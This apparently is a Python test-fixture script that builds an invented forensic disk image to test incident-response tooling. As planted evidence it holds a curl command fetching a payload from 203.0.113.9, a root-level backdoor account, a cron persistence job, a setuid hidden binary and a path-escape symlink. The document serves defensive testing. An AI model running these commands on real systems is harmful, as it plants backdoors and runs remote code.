"""Builds a tiny INVENTED case (not the real one) to test the tools."""
import json, os, struct, sys

T0 = 1767268800  # 2026-01-01T12:00:00Z


def build(d):
    root = os.path.join(d, "disk")

    def w(p, data, mode=0o644, t=T0 - 90 * 86400):
        f = root + p
        os.makedirs(os.path.dirname(f), exist_ok=True)
        with open(f, "wb") as fh:
            fh.write(data if isinstance(data, bytes) else data.encode())
        os.chmod(f, mode)
        os.utime(f, (t, t))

    w("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\nsvc_backup:x:0:0::/tmp:/bin/sh\n")
    w("/etc/group", "root:x:0:\n")
    w("/etc/cron.d/sync", "*/5 * * * * root /var/tmp/.c/sync\n")
    w("/etc/ssh/sshd_config", "PermitRootLogin yes\n")
    w("/etc/systemd/system/x.service", "[Service]\nExecStart=/bin/true\n")
    w("/home/ana/.bash_history", "ls\ncurl -o /var/tmp/.c/sync http://203.0.113.9/sync\n")
    w("/home/ana/.python_history", "import os\nos.system('id')\n# T1059.006 atomic red team label\n")
    w("/home/ana/.sh_history", "")
    w("/var/tmp/.c/sync", b"\x7fELF\x02\x01" + b"\0" * 40 + b"connect 203.0.113.9\0", 0o4755)
    w("/var/log/syslog", "2026-01-01T12:01:00+00:00 host useradd[1]: new user: name=svc_backup\n")
    os.makedirs(root + "/tmp", exist_ok=True)
    os.symlink("/etc/passwd", root + "/tmp/link")
    os.symlink("../../../../../../etc/hostname", root + "/tmp/escape")
    hx = lambda s: s.encode().hex().upper()

    def ev(n, exe, argv, key="exec", uid=0):
        t = f"{T0 + n}.100:{100 + n}"
        a = " ".join(f"a{i}={hx(x) if ' ' in x else chr(34) + x + chr(34)}" for i, x in enumerate(argv))
        return (f'type=SYSCALL msg=audit({t}): arch=c000003e syscall=59 success=yes exit=0 a0=1 ppid=10 pid={11 + n} auid=1000 uid={uid} '
                f'euid={uid} tty=pts0 comm="x" exe="{exe}" key="{key}"\n'
                f'type=EXECVE msg=audit({t}): argc={len(argv)} {a}\n'
                f'type=PROCTITLE msg=audit({t}): proctitle={(chr(0).join(argv)).encode().hex().upper()}\n')

    w("/var/log/audit/audit.log", ev(1, "/usr/bin/id", ["id"], uid=1000) + ev(20, "/usr/bin/curl", ["curl", "-o", "/var/tmp/.c/sync", "http://203.0.113.9/sync"], uid=1000)
      + ev(60, "/usr/sbin/useradd", ["useradd", "-o", "-u", "0", "svc_backup"], "identity") + ev(90, "/usr/bin/bash", ["bash", "-c", "chmod 4755 /var/tmp/.c/sync"]))
    rec = struct.pack("<hxxi32s4s32s256shhiii", 2, 0, b"~", b"~~", b"reboot", b"6.8.0", 0, 0, 0, T0 - 60, 0)
    w("/var/log/wtmp", rec + b"\0" * (384 - len(rec)))
    open(os.path.join(d, "ram.lime"), "wb").write(b"x")
    vol = os.path.join(d, "fakevol.py")
    open(vol, "w").write("import sys\nprint('Volatility 3 Framework\\n\\nPID\\tProcess\\tInfo')\n"
                         "[print(f'{i}\\tbash\\t{sys.argv[-1]} row {i} curl http://203.0.113.9/sync') for i in range(8)]\n")
    cfg = {"evidence_root": root, "memory_image": d + "/ram.lime", "vol_command": [sys.executable, vol],
           "attack_json": "", "cache_dir": d + "/cache", "ticket": d + "/ticket.md", "model": "sonnet",
           "max_turns_per_phase": 50, "allow_writable_test_evidence": True}
    open(d + "/ticket.md", "w").write("Fake test case")
    json.dump(cfg, open(d + "/config.json", "w"))
    os.makedirs(cfg["cache_dir"], exist_ok=True)
    return d + "/config.json"
